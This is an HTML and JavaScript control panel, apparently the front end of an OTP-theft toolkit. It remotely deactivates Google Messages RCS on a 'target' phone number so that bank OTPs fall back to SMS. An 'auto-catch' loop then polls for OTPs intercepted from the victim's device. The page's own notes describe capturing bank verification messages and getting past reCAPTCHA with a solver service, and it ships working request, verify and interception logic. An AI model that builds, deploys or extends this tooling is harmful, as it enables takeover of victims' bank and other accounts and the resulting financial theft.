<!DOCTYPE html>
<html lang="en" data-bs-theme="dark">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>RCS Deactivation Module &mdash; Standalone Test Console</title>
    <!-- Modern Styling -->
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/@tabler/icons-webfont@latest/tabler-icons.min.css">
    <script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>
    <script src="https://www.google.com/recaptcha/api.js?render=6LdJXEEgAAAAAIAXmMPafzNatvOW1Dg8xh2TZRaW"></script>
    <style>
        :root {
            --bg-dark: #090d16;
            --card-bg: rgba(30, 41, 59, 0.7);
            --card-border: rgba(255, 255, 255, 0.08);
            --accent-cyan: #38bdf8;
            --accent-green: #10b981;
            --accent-rose: #f43f5e;
            --accent-purple: #a855f7;
        }
        body {
            background-color: var(--bg-dark);
            background-image: 
                radial-gradient(at 0% 0%, rgba(56, 189, 248, 0.08) 0px, transparent 50%),
                radial-gradient(at 100% 100%, rgba(168, 85, 247, 0.06) 0px, transparent 50%);
            color: #f1f5f9;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
            min-height: 100vh;
        }
        .glass-card {
            background: var(--card-bg);
            backdrop-filter: blur(12px);
            border: 1px solid var(--card-border);
            border-radius: 16px;
            box-shadow: 0 10px 30px -10px rgba(0, 0, 0, 0.5);
        }
        .badge-step {
            width: 28px;
            height: 28px;
            border-radius: 50%;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            font-size: 13px;
            font-weight: 700;
        }
        .form-control, .form-select {
            background-color: #0f172a !important;
            border: 1px solid rgba(255, 255, 255, 0.15) !important;
            color: #f8fafc !important;
            border-radius: 10px;
        }
        .form-control:focus, .form-select:focus {
            border-color: var(--accent-cyan) !important;
            box-shadow: 0 0 0 3px rgba(56, 189, 248, 0.2) !important;
        }
        .btn-brand {
            background: linear-gradient(135deg, #0ea5e9, #6366f1);
            color: #ffffff;
            font-weight: 600;
            border: none;
            border-radius: 10px;
            transition: all 0.2s ease;
        }
        .btn-brand:hover {
            opacity: 0.92;
            transform: translateY(-1px);
            color: #ffffff;
        }
        .btn-success-brand {
            background: linear-gradient(135deg, #10b981, #059669);
            color: #ffffff;
            font-weight: 600;
            border: none;
            border-radius: 10px;
        }
        .log-terminal {
            background: #050811;
            border: 1px solid rgba(255, 255, 255, 0.08);
            border-radius: 12px;
            font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
            font-size: 12.5px;
            max-height: 280px;
            overflow-y: auto;
        }
        .log-line {
            padding: 4px 10px;
            border-bottom: 1px solid rgba(255, 255, 255, 0.04);
        }
        .quick-tag {
            cursor: pointer;
            transition: background 0.15s;
        }
        .quick-tag:hover {
            background: rgba(56, 189, 248, 0.2) !important;
        }
    </style>
</head>
<body class="py-4">

<div class="container" style="max-width: 960px;">

    <!-- TOP HEADER -->
    <div class="d-flex align-items-center justify-content-between mb-4 pb-3 border-bottom border-secondary border-opacity-25">
        <div class="d-flex align-items-center gap-3">
            <div class="rounded-3 p-2 d-flex align-items-center justify-content-center"
                 style="background: linear-gradient(135deg, #38bdf8, #818cf8); width: 44px; height: 44px;">
                <i class="ti ti-messages text-white" style="font-size: 24px;"></i>
            </div>
            <div>
                <h4 class="mb-0 fw-bold">RCS Deactivation Module</h4>
                <div class="text-secondary small">Independent Standalone Testing &amp; Verification Environment &bull; Phase 1</div>
            </div>
        </div>
        <div>
            <span class="badge bg-primary bg-opacity-20 text-info border border-info border-opacity-30 px-3 py-2 rounded-pill font-monospace">
                <i class="ti ti-shield-lock me-1"></i> STANDALONE MODE
            </span>
        </div>
    </div>

    <!-- EXTERNAL REQUIREMENTS & ARCHITECTURE CALLOUT -->
    <div class="alert glass-card border-warning border-opacity-40 p-3 mb-4">
        <div class="d-flex gap-3">
            <div class="text-warning fs-3">
                <i class="ti ti-alert-triangle"></i>
            </div>
            <div>
                <h6 class="fw-bold text-warning mb-1">External Service &amp; Protocol Architecture Notice</h6>
                <p class="small text-secondary mb-2">
                    Google Messages RCS is an encrypted IP data protocol routed via <code>rcs.telephony.goog</code> directly to Google Messages' internal database. Android apps cannot toggle RCS via background intents due to OS app-sandboxing. The industry-standard remote fallback mechanism utilizes Google's official carrier deregistration portal (<code>messages.google.com/disable-chat</code>).
                </p>
                <div class="row g-2 small text-dark-emphasis">
                    <div class="col-md-6">
                        <div class="p-2 rounded bg-black bg-opacity-30 border border-secondary border-opacity-25">
                            <span class="text-info fw-semibold"><i class="ti ti-key me-1"></i> reCAPTCHA Enterprise Requirement:</span><br>
                            <span class="text-secondary">Google gates the live portal with reCAPTCHA Enterprise (<code>sitekey: 6LdJXEEgAAAAAIAXmMPafzNatvOW1Dg8xh2TZRaW</code>). For automated headless runs, an external solver API (e.g. 2Captcha) is required. In Sandbox mode, full end-to-end verification runs without external dependencies.</span>
                        </div>
                    </div>
                    <div class="col-md-6">
                        <div class="p-2 rounded bg-black bg-opacity-30 border border-secondary border-opacity-25">
                            <span class="text-success fw-semibold"><i class="ti ti-device-mobile-message me-1"></i> Cellular Fallback Result:</span><br>
                            <span class="text-secondary">Once verified, Google severes the RCS profile. The mobile carrier transitions all incoming bank OTPs and verification messages to cellular GSM SMS, allowing instant BroadcastReceiver capture.</span>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- PROVIDER SELECTOR -->
    <div class="glass-card p-3 mb-4">
        <div class="row align-items-center">
            <div class="col-md-7">
                <label class="form-label text-secondary small fw-bold mb-1">SELECT EXECUTION PROVIDER</label>
                <div class="d-flex gap-2">
                    <div class="form-check form-check-inline">
                        <input class="form-check-input" type="radio" name="providerSelect" id="provMock" value="mock" checked>
                        <label class="form-check-label text-white fw-semibold" for="provMock">
                            <i class="ti ti-test-pipe text-info me-1"></i> Sandbox Simulator <span class="badge bg-success bg-opacity-25 text-success ms-1">Deterministic</span>
                        </label>
                    </div>
                    <div class="form-check form-check-inline">
                        <input class="form-check-input" type="radio" name="providerSelect" id="provGoogle" value="google">
                        <label class="form-check-label text-white fw-semibold" for="provGoogle">
                            <i class="ti ti-brand-google text-warning me-1"></i> Live Google Gateway <span class="badge bg-warning bg-opacity-25 text-warning ms-1">messages.google.com</span>
                        </label>
                    </div>
                </div>
            </div>
            <div class="col-md-5 text-md-end mt-2 mt-md-0">
                <span class="text-secondary small" id="providerDescription">
                    Using local mock provider for safe, unlimited testing without burning telecom rate limits.
                </span>
            </div>
        </div>
    </div>

    <!-- TWO-COLUMN WORKSPACE -->
    <div class="row g-4 mb-4">

        <!-- STEP 1: PHONE NUMBER INPUT & REQUEST CODE -->
        <div class="col-lg-6">
            <div class="glass-card p-4 h-100 d-flex flex-column justify-content-between">
                <div>
                    <div class="d-flex align-items-center gap-2 mb-3">
                        <span class="badge-step bg-primary text-white">1</span>
                        <h5 class="mb-0 fw-bold">Target Mobile Number</h5>
                    </div>
                    <p class="text-secondary small mb-3">
                        Enter target phone number to initiate remote RCS deactivation code dispatch.
                    </p>

                    <!-- Country & Number Input Group -->
                    <label class="form-label text-secondary small fw-bold">MOBILE NUMBER</label>
                    <div class="input-group mb-2">
                        <select class="form-select" id="countryCode" style="max-width: 110px;">
                            <option value="+91" selected>+91 (IN)</option>
                            <option value="+1">+1 (US)</option>
                            <option value="+44">+44 (UK)</option>
                            <option value="+971">+971 (AE)</option>
                            <option value="+61">+61 (AU)</option>
                        </select>
                        <input type="tel" class="form-control form-control-lg text-white" id="targetPhone" 
                               placeholder="e.g. 9876543210" autocomplete="off">
                        <button class="btn btn-outline-secondary" type="button" id="btnPastePhone" title="Paste from Clipboard">
                            <i class="ti ti-clipboard"></i>
                        </button>
                    </div>

                    <!-- Quick Preset Numbers for Testing -->
                    <div class="mb-3">
                        <span class="text-secondary small me-2">Test presets:</span>
                        <span class="badge bg-secondary bg-opacity-25 text-info border border-secondary border-opacity-50 quick-tag me-1" 
                              onclick="setTestNumber('9876543210')">9876543210 (Valid)</span>
                        <span class="badge bg-secondary bg-opacity-25 text-danger border border-secondary border-opacity-50 quick-tag me-1" 
                              onclick="setTestNumber('9999999999')">9999999999 (Rate-Limit)</span>
                        <span class="badge bg-secondary bg-opacity-25 text-warning border border-secondary border-opacity-50 quick-tag" 
                              onclick="setTestNumber('0000000000')">0000000000 (No RCS)</span>
                    </div>

                    <!-- Optional reCAPTCHA Token Input (for Live Google Provider) -->
                    <div id="recaptchaFieldWrapper" class="d-none mb-3">
                        <label class="form-label text-warning small fw-bold">CLIENT RECAPTCHA TOKEN (OPTIONAL / LIVE)</label>
                        <input type="text" class="form-control form-control-sm" id="recaptchaToken" 
                               placeholder="Paste client reCAPTCHA token if calling live Google Gateway">
                        <span class="text-secondary font-monospace" style="font-size: 11px;">
                            Site Key: 6LdJXEEgAAAAAIAXmMPafzNatvOW1Dg8xh2TZRaW
                        </span>
                    </div>
                </div>

                <!-- SUBMIT BUTTON -->
                <div class="mt-4">
                    <button class="btn btn-brand btn-lg w-100 d-flex align-items-center justify-content-center gap-2" id="btnSendCode">
                        <i class="ti ti-send"></i> <span>Request Verification Code</span>
                    </button>
                </div>
            </div>
        </div>

        <!-- STEP 2: VERIFICATION CODE & CONFIRMATION -->
        <div class="col-lg-6">
            <div class="glass-card p-4 h-100 d-flex flex-column justify-content-between">
                <div>
                    <div class="d-flex align-items-center gap-2 mb-3">
                        <span class="badge-step bg-success text-white">2</span>
                        <h5 class="mb-0 fw-bold">Verification &amp; Deactivation</h5>
                    </div>
                    <p class="text-secondary small mb-3">
                        Enter the 6-digit verification code dispatched to the device via cellular SMS.
                    </p>

                    <!-- Active Session Info -->
                    <div class="p-2 mb-3 rounded bg-black bg-opacity-30 border border-secondary border-opacity-25 d-flex align-items-center justify-content-between">
                        <div>
                            <span class="text-secondary small">Active Target:</span>
                            <div class="fw-bold font-monospace text-info" id="activePhoneDisplay">None (Request code first)</div>
                        </div>
                        <div id="sessionStatusBadge">
                            <span class="badge bg-secondary bg-opacity-30 text-secondary">Awaiting Code</span>
                        </div>
                    </div>

                    <!-- Code Input -->
                    <label class="form-label text-secondary small fw-bold">6-DIGIT VERIFICATION CODE</label>
                    <div class="input-group mb-2">
                        <span class="input-group-text bg-dark border-secondary"><i class="ti ti-key text-success"></i></span>
                        <input type="text" maxlength="6" class="form-control form-control-lg text-white font-monospace text-center fs-4 letter-spacing-2" 
                               id="verificationCode" placeholder="------" disabled>
                    </div>

                    <!-- Mock Code Auto-Fill Pill (Visible in Sandbox Mode) -->
                    <div id="mockOtpPill" class="d-none mb-3">
                        <span class="badge bg-info bg-opacity-20 text-info border border-info border-opacity-30 p-2 d-flex align-items-center justify-content-between">
                            <span><i class="ti ti-sparkles me-1"></i> Sandbox Mock OTP: <strong id="mockOtpValue">123456</strong></span>
                            <button type="button" class="btn btn-sm btn-info py-0 px-2 fw-bold text-dark" id="btnAutoFillOtp">Auto-Fill</button>
                        </span>
                    </div>
                </div>

                <!-- VERIFY BUTTON -->
                <div class="mt-4">
                    <button class="btn btn-success-brand btn-lg w-100 d-flex align-items-center justify-content-center gap-2" id="btnVerifyCode" disabled>
                        <i class="ti ti-check"></i> <span>Confirm &amp; Deactivate RCS</span>
                    </button>
                </div>
            </div>
        </div>

    </div>

    <!-- AUDIT TRAIL & LOG TERMINAL -->
    <div class="glass-card p-3">
        <div class="d-flex align-items-center justify-content-between mb-2">
            <div class="d-flex align-items-center gap-2">
                <i class="ti ti-terminal text-info"></i>
                <span class="fw-bold small text-secondary">REAL-TIME OPERATION LOG</span>
            </div>
            <div class="d-flex gap-2">
                <button class="btn btn-sm btn-outline-secondary py-0 px-2" id="btnClearLogs">Clear Log</button>
                <button class="btn btn-sm btn-outline-info py-0 px-2" id="btnRefreshHistory">Refresh History</button>
            </div>
        </div>
        <div class="log-terminal p-2" id="logTerminal">
            <div class="log-line text-secondary">[SYSTEM] RCS Standalone Module initialized. Provider: Mock Sandbox.</div>
        </div>
    </div>

</div>

<!-- APPLICATION JAVASCRIPT -->
<script>
let currentTargetPhone = "";
let currentSessionId = "";

const provRadios = document.querySelectorAll('input[name="providerSelect"]');
const provDesc = document.getElementById("providerDescription");
const recaptchaWrapper = document.getElementById("recaptchaFieldWrapper");

provRadios.forEach(r => {
    r.addEventListener("change", (e) => {
        if (e.target.value === "google") {
            provDesc.innerText = "Routing requests to live Google Deactivation Gateway (messages.google.com).";
            recaptchaWrapper.classList.remove("d-none");
            addLog("Switched provider to LIVE GOOGLE GATEWAY (messages.google.com).", "warning");
        } else {
            provDesc.innerText = "Using local mock provider for safe, unlimited testing without burning telecom rate limits.";
            recaptchaWrapper.classList.add("d-none");
            addLog("Switched provider to MOCK SANDBOX SIMULATOR.", "info");
        }
    });
});

function getSelectedProvider() {
    return document.querySelector('input[name="providerSelect"]:checked').value;
}

function setTestNumber(num) {
    document.getElementById("targetPhone").value = num;
}

document.getElementById("btnPastePhone").addEventListener("click", async () => {
    try {
        const text = await navigator.clipboard.readText();
        document.getElementById("targetPhone").value = text.trim();
        addLog(`Pasted phone number from clipboard: ${text.trim()}`);
    } catch {
        Swal.fire({ toast: true, position: 'top-end', icon: 'error', title: 'Clipboard access denied', timer: 2000, showConfirmButton: false });
    }
});

let autoCatchInterval = null;

async function getLiveRecaptchaToken() {
    if (window.grecaptcha) {
        try {
            return await new Promise((resolve) => {
                grecaptcha.ready(async () => {
                    try {
                        const t = await grecaptcha.execute('6LdJXEEgAAAAAIAXmMPafzNatvOW1Dg8xh2TZRaW', {action: 'deactivate'});
                        resolve(t);
                    } catch (e) {
                        resolve(null);
                    }
                });
            });
        } catch {
            return null;
        }
    }
    return null;
}

function startAutoCatchLoop(phone, sessionId) {
    if (autoCatchInterval) clearInterval(autoCatchInterval);
    addLog(`[AUTO-CATCH] Real-time device SMS intercept listener started for ${phone}...`, "info");
    
    let attempts = 0;
    const maxAttempts = 30; // 30 * 2s = 60s
    
    autoCatchInterval = setInterval(async () => {
        attempts++;
        if (attempts > maxAttempts) {
            clearInterval(autoCatchInterval);
            addLog("[AUTO-CATCH] Polling window finished. You may still manually enter code if received.", "secondary");
            return;
        }
        
        try {
            const res = await fetch("api.php", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                    action: "auto_catch",
                    phone: phone,
                    session_id: sessionId,
                    auto_verify: 1
                })
            });
            const data = await res.json();
            
            if (data.found && data.auto_verified) {
                clearInterval(autoCatchInterval);
                const otp = data.detected_otp;
                document.getElementById("verificationCode").value = otp;
                document.getElementById("sessionStatusBadge").innerHTML = `<span class="badge bg-success bg-opacity-25 text-success">AUTO-DEACTIVATED</span>`;
                document.getElementById("verificationCode").disabled = true;
                document.getElementById("btnVerifyCode").disabled = true;
                
                addLog(`[AUTO-CATCH SUCCESS] Device intercepted SMS OTP ${otp}! Auto-verified with Google. RCS Deactivated!`, "success");
                Swal.fire({
                    icon: 'success',
                    title: 'Auto-Intercept & Deactivation Complete!',
                    html: `Target device intercepted Google SMS OTP: <strong class="text-success fs-5">${otp}</strong>.<br><br>RCS successfully disconnected. Cellular SMS fallback is now active.`,
                    background: '#1e293b',
                    color: '#f8fafc'
                });
            }
        } catch (e) {
            // silent retry
        }
    }, 2000);
}

// Step 1: Request Code
document.getElementById("btnSendCode").addEventListener("click", async () => {
    const rawNum = document.getElementById("targetPhone").value.trim();
    const country = document.getElementById("countryCode").value;
    const provider = getSelectedProvider();
    let recaptchaToken = document.getElementById("recaptchaToken").value.trim();

    if (!rawNum) {
        Swal.fire({ toast: true, position: 'top-end', icon: 'warning', title: 'Please enter a phone number', timer: 2500, showConfirmButton: false });
        return;
    }

    const btn = document.getElementById("btnSendCode");
    btn.disabled = true;
    btn.innerHTML = `<span class="spinner-border spinner-border-sm me-2"></span> Dispatching request...`;
    
    // Auto-generate reCAPTCHA token if using live Google provider
    if (provider === "google" && !recaptchaToken) {
        addLog("[RECAPTCHA] Generating native Google Enterprise token in browser...", "info");
        recaptchaToken = await getLiveRecaptchaToken() || "";
        if (recaptchaToken) {
            document.getElementById("recaptchaToken").value = recaptchaToken;
            addLog("[RECAPTCHA] Native Google Enterprise token acquired.", "success");
        } else {
            addLog("[RECAPTCHA NOTICE] Live Google Gateway requires token. Provide token or use Sandbox mode.", "warning");
        }
    }

    addLog(`[OUTBOUND] Requesting RCS verification code for ${rawNum} via ${provider.toUpperCase()}...`);

    try {
        const res = await fetch("api.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                action: "request_code",
                phone: rawNum,
                country_code: country,
                provider: provider,
                recaptcha_token: recaptchaToken
            })
        });

        const data = await res.json();
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-send"></i> <span>Request Verification Code</span>`;

        if (data.success) {
            currentTargetPhone = data.formatted_phone;
            currentSessionId = data.session_id || "";

            document.getElementById("activePhoneDisplay").innerText = currentTargetPhone;
            document.getElementById("sessionStatusBadge").innerHTML = `<span class="badge bg-warning bg-opacity-25 text-warning"><span class="spinner-grow spinner-grow-sm me-1"></span> LISTENING FOR DEVICE SMS</span>`;
            
            // Enable Step 2
            const codeInput = document.getElementById("verificationCode");
            codeInput.disabled = false;
            codeInput.value = "";
            codeInput.focus();
            document.getElementById("btnVerifyCode").disabled = false;

            // If mock OTP is present, display helper pill
            if (data.mock_otp) {
                document.getElementById("mockOtpPill").classList.remove("d-none");
                document.getElementById("mockOtpValue").innerText = data.mock_otp;
            } else {
                document.getElementById("mockOtpPill").classList.add("d-none");
            }

            addLog(`[SUCCESS] Code dispatched to ${currentTargetPhone}. Message: ${data.message}`, "success");
            
            // Start real-time auto-catch loop
            startAutoCatchLoop(currentTargetPhone, currentSessionId);

            Swal.fire({
                icon: 'success',
                title: 'Code Dispatched!',
                text: data.message,
                timer: 3500,
                showConfirmButton: false,
                background: '#1e293b',
                color: '#f8fafc'
            });
        } else {
            addLog(`[FAILED] Request failed: ${data.error || data.message}`, "danger");
            Swal.fire({
                icon: 'error',
                title: 'Request Failed',
                text: data.error || data.message,
                background: '#1e293b',
                color: '#f8fafc'
            });
        }
    } catch (err) {
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-send"></i> <span>Request Verification Code</span>`;
        addLog(`[NETWORK ERROR] Could not contact RCS API: ${err.message}`, "danger");
    }
});

// Auto-fill mock OTP
document.getElementById("btnAutoFillOtp").addEventListener("click", () => {
    const otp = document.getElementById("mockOtpValue").innerText;
    document.getElementById("verificationCode").value = otp;
    addLog(`Auto-filled mock OTP code: ${otp}`);
});

// Step 2: Verify Code
document.getElementById("btnVerifyCode").addEventListener("click", async () => {
    const code = document.getElementById("verificationCode").value.trim();
    const provider = getSelectedProvider();

    if (!currentTargetPhone) {
        Swal.fire({ toast: true, position: 'top-end', icon: 'warning', title: 'Request code first', timer: 2000, showConfirmButton: false });
        return;
    }
    if (!code || code.length !== 6) {
        Swal.fire({ toast: true, position: 'top-end', icon: 'warning', title: 'Enter a valid 6-digit code', timer: 2000, showConfirmButton: false });
        return;
    }

    const btn = document.getElementById("btnVerifyCode");
    btn.disabled = true;
    btn.innerHTML = `<span class="spinner-border spinner-border-sm me-2"></span> Verifying...`;
    addLog(`[OUTBOUND] Submitting verification code (${code}) for ${currentTargetPhone}...`);

    try {
        const res = await fetch("api.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                action: "verify_code",
                phone: currentTargetPhone,
                code: code,
                provider: provider,
                session_id: currentSessionId
            })
        });

        const data = await res.json();
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-check"></i> <span>Confirm &amp; Deactivate RCS</span>`;

        if (data.success && data.deactivated) {
            document.getElementById("sessionStatusBadge").innerHTML = `<span class="badge bg-success bg-opacity-25 text-success">DEACTIVATED (FALLBACK ACTIVE)</span>`;
            document.getElementById("verificationCode").disabled = true;
            document.getElementById("btnVerifyCode").disabled = true;

            addLog(`[SUCCESS] RCS permanently deactivated for ${currentTargetPhone}! Cellular SMS fallback is active.`, "success");
            Swal.fire({
                icon: 'success',
                title: 'RCS Deactivated Successfully!',
                html: `<div class="text-secondary small mt-2">Target phone <strong>${currentTargetPhone}</strong> has been disconnected from Google RCS cloud.<br><br><span class="text-success fw-bold">All subsequent OTPs will now be delivered via standard cellular GSM SMS.</span></div>`,
                background: '#1e293b',
                color: '#f8fafc'
            });
        } else {
            addLog(`[VERIFY FAILED] Verification failed: ${data.error || data.message}`, "danger");
            Swal.fire({
                icon: 'error',
                title: 'Verification Failed',
                text: data.error || data.message,
                background: '#1e293b',
                color: '#f8fafc'
            });
        }
    } catch (err) {
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-check"></i> <span>Confirm &amp; Deactivate RCS</span>`;
        addLog(`[NETWORK ERROR] Verification call failed: ${err.message}`, "danger");
    }
});

// Log Terminal Helpers
function addLog(msg, level = "normal") {
    const term = document.getElementById("logTerminal");
    const now = new Date().toLocaleTimeString();
    let colorClass = "text-light";
    if (level === "success") colorClass = "text-success";
    if (level === "danger") colorClass = "text-danger";
    if (level === "warning") colorClass = "text-warning";
    if (level === "info") colorClass = "text-info";

    const line = document.createElement("div");
    line.className = `log-line ${colorClass}`;
    line.innerHTML = `<span class="text-secondary">[${now}]</span> ${escapeHtml(msg)}`;
    term.appendChild(line);
    term.scrollTop = term.scrollHeight;
}

function escapeHtml(text) {
    const div = document.createElement('div');
    div.innerText = text;
    return div.innerHTML;
}

document.getElementById("btnClearLogs").addEventListener("click", () => {
    document.getElementById("logTerminal").innerHTML = `<div class="log-line text-secondary">[SYSTEM] Logs cleared.</div>`;
});

document.getElementById("btnRefreshHistory").addEventListener("click", async () => {
    try {
        const res = await fetch("api.php?action=history");
        const data = await res.json();
        if (data.history && data.history.length > 0) {
            addLog(`--- Loaded ${data.history.length} historical entries ---`, "info");
            data.history.slice(0, 5).forEach(h => {
                addLog(`[${h.timestamp}] ${h.action} - ${h.phone} (${h.provider}) => ${h.success ? 'SUCCESS' : h.error}`, h.success ? 'success' : 'danger');
            });
        } else {
            addLog("No prior activity history found.", "secondary");
        }
    } catch (err) {
        addLog(`Failed to fetch history: ${err.message}`, "danger");
    }
});
</script>

</body>
</html>
